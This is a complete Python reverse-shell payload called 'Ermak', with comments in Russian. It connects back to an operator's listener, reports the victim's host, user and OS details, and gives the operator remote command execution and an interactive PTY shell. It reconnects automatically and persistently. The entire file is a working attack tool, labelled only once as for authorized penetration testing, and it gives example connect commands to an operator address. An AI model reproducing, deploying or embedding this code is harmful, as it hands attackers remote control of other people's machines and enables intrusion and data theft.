#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
🪓 ЕРМАК · reverse shell — PAYLOAD (connect-back).

Внутри: реальный TCP-сокет, exec с выводом и кодом возврата, reconnect с
backoff+jitter, keepalive (PING/PONG) и детект мёртвого пира, обработка ошибок
без голых трейсбеков. Только стандартная библиотека, Python 3.8+.

ПРОТОКОЛ v2 — каждый кадр типизирован:
    [4 байта длины BE][1 байт kind][payload]
    0x01 META    payload -> оператор: json метаданных машины
    0x02 CTRL    оператор -> payload: json {"action": ...}
    0x03 PING    keepalive
    0x04 PONG    ответ на ping
    0x05 RESULT  payload -> оператор: json {"rc": int, "out": b64, "err": b64}
    0x06 DATA    сырой поток pty (интерактивная сессия)

ЗАПУСК
    python3 revshell.py -H 10.0.0.5 -P 4444
    python3 revshell.py -H 10.0.0.5 -P 4444 --exec 'id; uname -a'
    python3 revshell.py -H 10.0.0.5 -P 4444 --reconnect --interval 2
"""

from __future__ import annotations

import argparse
import base64
import errno
import getpass
import json
import os
import platform
import queue
import random
import select
import signal
import socket
import struct
import subprocess
import sys
import threading
import time

try:
    import fcntl
    import pty
    import termios
    POSIX_PTY = True
except ImportError:  # Windows: работаем на пайпах
    POSIX_PTY = False


PROTO_VERSION = 2
FRAME_HDR = struct.Struct("!I")
KIND_META = 0x01
KIND_CTRL = 0x02
KIND_PING = 0x03
KIND_PONG = 0x04
KIND_RESULT = 0x05
KIND_DATA = 0x06

MAX_FRAME = 16 * 1024 * 1024
READ_SIZE = 65536

C_RESET = "\033[0m"
C_DIM = "\033[2m"
C_RED = "\033[31m"
C_GREEN = "\033[32m"
C_YELLOW = "\033[33m"
C_CYAN = "\033[36m"
C_BOLD = "\033[1m"


# ──────────────────────────────── утилиты ────────────────────────────────

def color_enabled(stream=None) -> bool:
    stream = stream or sys.stderr
    if os.environ.get("NO_COLOR") is not None:
        return False
    try:
        return bool(stream.isatty())
    except (AttributeError, ValueError):
        return False


def log(msg: str, color: str = "") -> None:
    if color and color_enabled():
        sys.stderr.write("%s[ermak]%s %s\n" % (color, C_RESET, msg))
    else:
        sys.stderr.write("[ermak] %s\n" % msg)
    sys.stderr.flush()


def b64e(data: bytes) -> str:
    return base64.b64encode(data).decode("ascii")


def b64d(text: str) -> bytes:
    if not text:
        return b""
    try:
        return base64.b64decode(text.encode("ascii"), validate=False)
    except (ValueError, UnicodeEncodeError):
        return b""


def pick_shell() -> str:
    """Первый пригодный шелл: bash -> sh -> $SHELL."""
    for candidate in ("/bin/bash", "/usr/bin/bash", "/bin/sh", "/usr/bin/sh", "/bin/dash"):
        if os.path.isfile(candidate) and os.access(candidate, os.X_OK):
            return candidate
    env_shell = os.environ.get("SHELL")
    return env_shell or "/bin/sh"


def describe_os_error(exc: OSError) -> str:
    mapping = {
        errno.ECONNREFUSED: "соединение отклонено (порт закрыт или слушателя нет)",
        errno.ETIMEDOUT: "превышен таймаут соединения",
        errno.EHOSTUNREACH: "хост недостижим",
        errno.ENETUNREACH: "сеть недостижима",
        errno.EADDRNOTAVAIL: "нет свободного локального адреса",
        errno.EACCES: "доступ запрещен",
        errno.EPIPE: "обрыв канала (peer закрыл соединение)",
        errno.ECONNRESET: "соединение сброшено удалённой стороной",
        errno.EHOSTDOWN: "хост лежит",
    }
    err = getattr(exc, "errno", None)
    tail = mapping.get(err) or getattr(exc, "strerror", None) or str(exc)
    if err:
        return "%s (errno=%d %s)" % (tail, err, os.strerror(err))
    return tail


# ──────────────────────────────── канал ────────────────────────────────

class ChannelError(Exception):
    """Сбой канала связи."""


class ChannelTimeout(ChannelError):
    """Тишина в канале (idle) — это не поломка."""


class Channel:
    """Типизированный кадровый канал поверх TCP."""

    def __init__(self, sock: socket.socket, timeout: float | None = None) -> None:
        self.sock = sock
        self.timeout = timeout
        if timeout is not None:
            sock.settimeout(timeout)
        self._buf = bytearray()
        self._pending = 0
        self._lock = threading.Lock()
        self.closed = False

    # ── отправка ──
    def send(self, kind: int, payload: bytes = b"") -> None:
        if isinstance(payload, str):
            payload = payload.encode("utf-8", "replace")
        with self._lock:
            if self.closed:
                raise ChannelError("канал закрыт")
            try:
                self.sock.sendall(FRAME_HDR.pack(len(payload) + 1) + bytes([kind]) + payload)
            except OSError as exc:
                self.closed = True
                raise ChannelError("отправка не прошла: %s" % describe_os_error(exc)) from exc

    def send_json(self, kind: int, obj: dict) -> None:
        self.send(kind, json.dumps(obj, ensure_ascii=False).encode("utf-8"))

    # ── приём ──
    def _fill(self) -> None:
        try:
            chunk = self.sock.recv(READ_SIZE)
        except socket.timeout as exc:
            raise ChannelTimeout("тишина в канале") from exc
        except OSError as exc:
            self.closed = True
            raise ChannelError("чтение не прошло: %s" % describe_os_error(exc)) from exc
        if not chunk:
            self.closed = True
            raise ChannelError("соединение разорвано удалённой стороной")
        self._buf.extend(chunk)

    def _need(self, size: int) -> bytes:
        while len(self._buf) < size:
            self._fill()
        chunk = bytes(self._buf[:size])
        del self._buf[:size]
        return chunk

    def recv(self):
        """-> (kind, payload). ChannelTimeout, если канал молчит дольше timeout."""
        if self._pending == 0:
            (length,) = FRAME_HDR.unpack(self._need(4))
            if length < 1 or length > MAX_FRAME:
                raise ChannelError("нереальный размер кадра: %d" % length)
            self._pending = length
        while len(self._buf) < self._pending:
            self._fill()
        frame = bytes(self._buf[:self._pending])
        del self._buf[:self._pending]
        self._pending = 0
        return frame[0], frame[1:]

    def close(self) -> None:
        self.closed = True
        try:
            self.sock.shutdown(socket.SHUT_RDWR)
        except OSError:
            pass
        try:
            self.sock.close()
        except OSError:
            pass


# ──────────────────────────────── удалённый шелл ────────────────────────────────

class RemoteShell:
    """Интерактивный шелл в псевдотерминале; на Windows / без PTY — на пайпах."""

    def __init__(self, command: str, cwd=None, env=None, use_pty: bool = True,
                 rows: int = 24, cols: int = 120) -> None:
        self.command = command
        self.proc = None
        self.master = None
        self.use_pty = False
        self._q = queue.Queue()
        self._env = env if env is not None else os.environ.copy()

        if use_pty and POSIX_PTY:
            master = slave = None
            try:
                master, slave = pty.openpty()
                self._set_winsize(master, rows, cols)
                self.proc = subprocess.Popen(
                    command, shell=True, stdin=slave, stdout=slave, stderr=slave,
                    cwd=cwd, env=self._env, preexec_fn=self._preexec(slave), close_fds=True)
                self.master = master
                self.use_pty = True
            except (OSError, ValueError) as exc:
                log("PTY не поднялся (%s) — перехожу на пайпы" % exc)
                self.proc = None
            finally:
                if slave is not None:
                    try:
                        os.close(slave)
                    except OSError:
                        pass
                if master is not None and not self.use_pty:
                    try:
                        os.close(master)
                    except OSError:
                        pass
                    self.master = None

        if self.proc is None:
            self.proc = subprocess.Popen(
                command, shell=True, stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT, cwd=cwd, env=self._env, close_fds=True)

        self._start_reader()

    @staticmethod
    def _preexec(slave_fd: int):
        """Процесс — лидер сессии, pty — его controlling terminal."""
        def _fn() -> None:
            os.setsid()
            try:
                fcntl.ioctl(slave_fd, termios.TIOCSCTTY, 0)
            except OSError:
                pass
        return _fn

    @staticmethod
    def _set_winsize(fd: int, rows: int, cols: int) -> None:
        try:
            fcntl.ioctl(fd, termios.TIOCSWINSZ, struct.pack("HHHH", rows, cols, 0, 0))
        except OSError:
            pass

    def resize(self, rows: int, cols: int) -> None:
        if self.use_pty and self.master is not None:
            self._set_winsize(self.master, rows, cols)

    def _start_reader(self) -> None:
        def pump_pty() -> None:
            while True:
                try:
                    ready, _, _ = select.select([self.master], [], [], 0.25)
                except (OSError, ValueError):
                    break
                if not ready:
                    if self.exited():
                        break
                    continue
                try:
                    data = os.read(self.master, READ_SIZE)
                except OSError as exc:
                    if exc.errno in (errno.EIO, errno.EBADF):
                        break
                    continue
                if not data:
                    break
                self._q.put(data)
            self._q.put(b"")

        def pump_pipe() -> None:
            stream = self.proc.stdout
            while True:
                try:
                    data = stream.read(4096)
                except (OSError, ValueError):
                    break
                if not data:
                    break
                self._q.put(data)
            self._q.put(b"")

        target = pump_pty if self.use_pty else pump_pipe
        threading.Thread(target=target, name="shell-reader", daemon=True).start()

    def read(self, timeout: float = 0.5):
        """None — данных нет; b'' — EOF (шелл умер)."""
        try:
            return self._q.get(timeout=timeout)
        except queue.Empty:
            return None

    def write(self, data: bytes) -> None:
        if self.use_pty:
            try:
                os.write(self.master, data)
            except OSError as exc:
                if exc.errno in (errno.EIO, errno.EBADF, errno.EPIPE):
                    return
                raise
        else:
            if self.proc.stdin is None:
                raise ChannelError("stdin шелла закрыт")
            try:
                self.proc.stdin.write(data)
                self.proc.stdin.flush()
            except (OSError, ValueError) as exc:
                raise ChannelError("запись в шелл не прошла: %s" % exc) from exc

    def drain(self) -> None:
        """Сбросить накопившийся вывод (перед входом в интерактив)."""
        while True:
            try:
                item = self._q.get_nowait()
            except queue.Empty:
                return
            if item == b"":
                return

    def exited(self) -> bool:
        return self.proc is not None and self.proc.poll() is not None

    def pending(self) -> int:
        return self._q.qsize()

    def terminate(self) -> None:
        if self.proc is None or self.proc.poll() is not None:
            return
        try:
            os.killpg(os.getpgid(self.proc.pid), signal.SIGKILL)
        except (OSError, ProcessLookupError):
            try:
                self.proc.kill()
            except OSError:
                pass
        try:
            self.proc.wait(timeout=2)
        except subprocess.TimeoutExpired:
            pass


# ──────────────────────────────── exec ────────────────────────────────

def run_exec_capture(cmd: str, shell: str, cwd=None, timeout: float = 60.0):
    """Выполнить команду на цели и забрать stdout/stderr. -> (rc, out, err)."""
    try:
        proc = subprocess.Popen([shell, "-c", cmd], stdout=subprocess.PIPE,
                                stderr=subprocess.PIPE, stdin=subprocess.DEVNULL,
                                cwd=cwd, close_fds=True)
    except OSError as exc:
        return 127, b"", ("не удалось запустить %s: %s" % (shell, describe_os_error(exc))).encode()
    try:
        out, err = proc.communicate(timeout=timeout)
    except subprocess.TimeoutExpired:
        proc.kill()
        try:
            out, err = proc.communicate(timeout=5)
        except subprocess.TimeoutExpired:
            out, err = b"", b""
        return 124, out or b"", (err or b"") + ("\n[⏳ таймаут %gs]" % timeout).encode()
    return proc.returncode, out or b"", err or b""


def run_exec_pty(cmd: str, shell: str, cwd=None, timeout: float = 60.0):
    """Та же команда, но в псевдотерминале: цвета, размер терминала, job control."""
    if not POSIX_PTY:
        return run_exec_capture(cmd, shell, cwd, timeout)
    master = slave = None
    try:
        master, slave = pty.openpty()
        proc = subprocess.Popen([shell, "-c", cmd], stdin=slave, stdout=slave, stderr=slave,
                                cwd=cwd, start_new_session=True, close_fds=True)
    except OSError as exc:
        for fd in (master, slave):
            if fd is not None:
                try:
                    os.close(fd)
                except OSError:
                    pass
        return run_exec_capture(cmd, shell, cwd, timeout)
    finally:
        if slave is not None:
            try:
                os.close(slave)
            except OSError:
                pass

    buf = bytearray()
    deadline = time.time() + timeout
    while True:
        if time.time() > deadline:
            try:
                proc.kill()
            except OSError:
                pass
            buf += ("\n[⏳ таймаут %gs]" % timeout).encode()
            break
        try:
            ready, _, _ = select.select([master], [], [], 0.2)
        except OSError:
            break
        if ready:
            try:
                data = os.read(master, READ_SIZE)
            except OSError:
                break
            if not data:
                break
            buf += data
        elif proc.poll() is not None:
            # процесс умер — дочитываем хвост
            try:
                while True:
                    data = os.read(master, READ_SIZE)
                    if not data:
                        break
                    buf += data
            except OSError:
                pass
            break
    rc = proc.poll()
    if rc is None:
        try:
            rc = proc.wait(timeout=2)
        except subprocess.TimeoutExpired:
            rc = 124
    try:
        os.close(master)
    except OSError:
        pass
    return rc, bytes(buf), b""


# ──────────────────────────────── сеть ────────────────────────────────

def connect(host: str, port: int, timeout: float) -> socket.socket:
    try:
        infos = socket.getaddrinfo(host, port, 0, socket.SOCK_STREAM)
    except socket.gaierror as exc:
        raise ChannelError("резолв %s не прошёл: %s" % (host, exc)) from exc
    last = None
    for af, stype, proto, _canon, sa in infos:
        sock = socket.socket(af, stype, proto)
        sock.settimeout(timeout)
        try:
            sock.connect(sa)
            try:
                sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
                sock.setsockopt(socket.SOL_SOCKET, socket.SO_KEEPALIVE, 1)
            except OSError:
                pass
            sock.settimeout(None)
            return sock
        except OSError as exc:
            last = exc
            try:
                sock.close()
            except OSError:
                pass
    raise ChannelError("коннект к %s:%d не удался: %s"
                       % (host, port, describe_os_error(last) if last else "нет адресов"))


def collect_meta(shell_cmd: str) -> dict:
    meta = {
        "proto": PROTO_VERSION,
        "host": socket.gethostname(),
        "cwd": os.getcwd(),
        "pid": os.getpid(),
        "shell": shell_cmd,
        "os": platform.platform(),
        "python": platform.python_version(),
    }
    try:
        meta["user"] = getpass.getuser()
    except Exception:
        meta["user"] = os.environ.get("USER") or os.environ.get("LOGNAME") or "?"
    try:
        meta["uid"] = os.getuid()
        meta["euid"] = os.geteuid()
    except AttributeError:
        pass
    return meta


# ──────────────────────────────── payload ────────────────────────────────

class Payload:
    def __init__(self, cfg: argparse.Namespace) -> None:
        self.cfg = cfg
        self.shell = cfg.shell or pick_shell()
        self.stop = threading.Event()

    # ── одна сессия ──
    def session(self) -> int:
        cfg = self.cfg
        sock = connect(cfg.host, cfg.port, cfg.timeout)
        chan = Channel(sock, timeout=cfg.idle)
        log("коннект %s:%d — ОК" % (cfg.host, cfg.port), C_GREEN)

        stop = threading.Event()
        pty_on = threading.Event()
        last_rx = [time.time()]
        shell = None
        try:
            chan.send_json(KIND_META, collect_meta(self.shell))

            if cfg.exec_cmd:
                rc, out, err = run_exec_capture(cfg.exec_cmd, self.shell, cfg.cwd, cfg.cmd_timeout)
                chan.send_json(KIND_RESULT, {"rc": rc, "out": b64e(out), "err": b64e(err)})
                time.sleep(cfg.exit_delay)
                return rc

            env = os.environ.copy()
            env.setdefault("TERM", "xterm-256color")
            env.setdefault("LANG", "C.UTF-8")
            shell = RemoteShell("%s -i" % self.shell, cwd=cfg.cwd, env=env,
                                use_pty=not cfg.no_pty, rows=cfg.rows, cols=cfg.cols)
            log("шелл поднят: %s -i (pty=%s)" % (self.shell, not cfg.no_pty), C_DIM)

            threads = [
                threading.Thread(target=self._reader, args=(chan, shell, pty_on, stop, last_rx),
                                 name="sock-reader", daemon=True),
                threading.Thread(target=self._pump, args=(chan, shell, pty_on, stop),
                                 name="pty-pump", daemon=True),
                threading.Thread(target=self._watchdog, args=(chan, stop, last_rx),
                                 name="watchdog", daemon=True),
            ]
            for thread in threads:
                thread.start()

            if cfg.stdin_bridge:
                threading.Thread(target=self._stdin_bridge, args=(chan, shell, stop),
                                 name="stdin-bridge", daemon=True).start()

            while not stop.is_set() and not self.stop.is_set():
                time.sleep(0.25)
            return 0
        finally:
            stop.set()
            if shell is not None:
                shell.terminate()
            chan.close()

    # ── читаем команды оператора ──
    def _reader(self, chan: Channel, shell, pty_on, stop, last_rx) -> None:
        while not stop.is_set():
            try:
                kind, payload = chan.recv()
            except ChannelTimeout:
                continue
            except ChannelError as exc:
                if not stop.is_set():
                    log("канал: %s" % exc)
                stop.set()
                return
            last_rx[0] = time.time()

            if kind == KIND_PING:
                try:
                    chan.send(KIND_PONG)
                except ChannelError:
                    stop.set()
                    return
                continue

            if kind == KIND_DATA:
                # сырой ввод в интерактивную pty-сессию
                if pty_on.is_set():
                    try:
                        shell.write(payload)
                    except (ChannelError, OSError) as exc:
                        log("запись в шелл: %s" % exc)
                        stop.set()
                        return
                continue

            if kind == KIND_CTRL:
                try:
                    body = json.loads(payload.decode("utf-8", "replace"))
                except ValueError:
                    body = {}
                action = body.get("action", "")
                if action == "exec":
                    # отдельный поток: ридер не должен молчать во время долгой команды
                    threading.Thread(
                        target=self._run_exec, args=(chan, body, shell),
                        name="exec-worker", daemon=True).start()
                elif action == "close":
                    log("оператор попросил закрыть сессию")
                    stop.set()
                    return
                elif action == "resize":
                    try:
                        shell.resize(int(body.get("rows", 24)), int(body.get("cols", 120)))
                    except (TypeError, ValueError):
                        pass
                elif action == "pty_on":
                    shell.drain()
                    pty_on.set()
                elif action == "pty_off":
                    pty_on.clear()
                continue

    def _run_exec(self, chan: Channel, body: dict, shell) -> None:
        cmd = str(body.get("cmd", ""))
        mode = str(body.get("mode", "exec"))
        try:
            if mode == "pty":
                rc, out, err = run_exec_pty(cmd, self.shell, self.cfg.cwd, self.cfg.cmd_timeout)
            else:
                rc, out, err = run_exec_capture(cmd, self.shell, self.cfg.cwd, self.cfg.cmd_timeout)
        except Exception as exc:  # страховка: ошибка исполнения не должна рвать канал
            rc, out, err = 125, b"", ("внутренняя ошибка exec: %r" % exc).encode()
        try:
            chan.send_json(KIND_RESULT, {"rc": rc, "out": b64e(out), "err": b64e(err)})
        except ChannelError as exc:
            log("результат не ушёл: %s" % exc)

    # ── выкачиваем pty в сокет ──
    def _pump(self, chan: Channel, shell, pty_on, stop) -> None:
        while not stop.is_set():
            if not pty_on.is_set():
                time.sleep(0.1)
                continue
            data = shell.read(timeout=0.5)
            if data is None:
                if shell.exited() and shell.pending() == 0:
                    break
                continue
            if data == b"":
                break
            try:
                chan.send(KIND_DATA, data)
            except ChannelError as exc:
                log("отправка: %s" % exc)
                stop.set()
                return

    # ── мёртвый пир ──
    def _watchdog(self, chan: Channel, stop, last_rx) -> None:
        dead_after = self.cfg.dead_after
        if dead_after <= 0:
            return
        while not stop.is_set():
            stop.wait(1.0)
            if stop.is_set():
                return
            silence = time.time() - last_rx[0]
            if silence > dead_after:
                log("пир молчит %.0fс — рву канал" % silence, C_YELLOW)
                try:
                    chan.sock.shutdown(socket.SHUT_RDWR)
                except OSError:
                    pass
                stop.set()
                return

    # ── мост локального stdin ──
    def _stdin_bridge(self, chan: Channel, shell, stop) -> None:
        try:
            fd = sys.stdin.fileno()
        except (AttributeError, ValueError):
            return
        while not stop.is_set():
            try:
                data = os.read(fd, 1024)
            except OSError:
                break
            if not data:
                break
            try:
                shell.write(data)
            except (ChannelError, OSError):
                break


def build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(
        prog="revshell.py",
        description="🪓 ЕРМАК reverse shell — payload (connect-back), авторизованный пентест.")
    p.add_argument("-H", "--host", required=True, help="адрес обработчика")
    p.add_argument("-P", "--port", required=True, type=int, help="порт обработчика")
    p.add_argument("-c", "--exec", dest="exec_cmd", default=None,
                   help="выполнить команду на старте, отдать вывод оператору и выйти")
    p.add_argument("-s", "--shell", default=None, help="шелл (по умолчанию: bash -> sh)")
    p.add_argument("-C", "--cwd", default=None, help="рабочий каталог")
    p.add_argument("--stdin", dest="stdin_bridge", action="store_true",
                   help="мостить локальный stdin в интерактивную сессию")
    p.add_argument("--no-pty", action="store_true", help="без псевдотерминала (пайпы)")
    p.add_argument("--reconnect", action="store_true", help="переподключаться после обрыва")
    p.add_argument("--interval", type=float, default=5.0, help="базовая пауза reconnect (с)")
    p.add_argument("--max-interval", type=float, default=30.0, help="потолок backoff (с)")
    p.add_argument("--max-retries", type=int, default=0, help="0 = бесконечно")
    p.add_argument("--timeout", type=float, default=10.0, help="таймаут коннекта (с)")
    p.add_argument("--idle", type=float, default=5.0, help="таймаут тишины в канале (с)")
    p.add_argument("--dead-after", type=float, default=60.0,
                   help="сколько секунд молчания считать мёртвым пиром (0 = выкл)")
    p.add_argument("--cmd-timeout", type=float, default=60.0, help="таймаут одной команды (с)")
    p.add_argument("--exit-delay", type=float, default=1.0,
                   help="пауза перед выходом в режиме --exec (с)")
    p.add_argument("--rows", type=int, default=24, help="строки терминала")
    p.add_argument("--cols", type=int, default=120, help="колонки терминала")
    p.add_argument("--version", action="version", version="ermak revshell payload v2")
    return p


def main(argv=None) -> int:
    cfg = build_parser().parse_args(argv)
    payload = Payload(cfg)

    attempt = 0
    while True:
        try:
            payload.session()
            attempt = 0
        except ChannelError as exc:
            log("сессия упала: %s" % exc, C_RED)
        except KeyboardInterrupt:
            log("прервано")
            return 130
        except Exception as exc:
            log("непредвиденный сбой: %r" % exc, C_RED)

        if not cfg.reconnect:
            log("сессия закрыта")
            return 0
        if cfg.max_retries and attempt >= cfg.max_retries:
            log("лимит попыток исчерпан")
            return 1

        delay = min(cfg.max_interval, cfg.interval * (2 ** min(attempt, 6)))
        delay += random.uniform(0, max(0.1, cfg.interval * 0.5))
        attempt += 1
        log("переподключение через %.1fс (попытка %d)" % (delay, attempt), C_YELLOW)
        try:
            time.sleep(delay)
        except KeyboardInterrupt:
            log("прервано")
            return 130


if __name__ == "__main__":
    sys.exit(main())
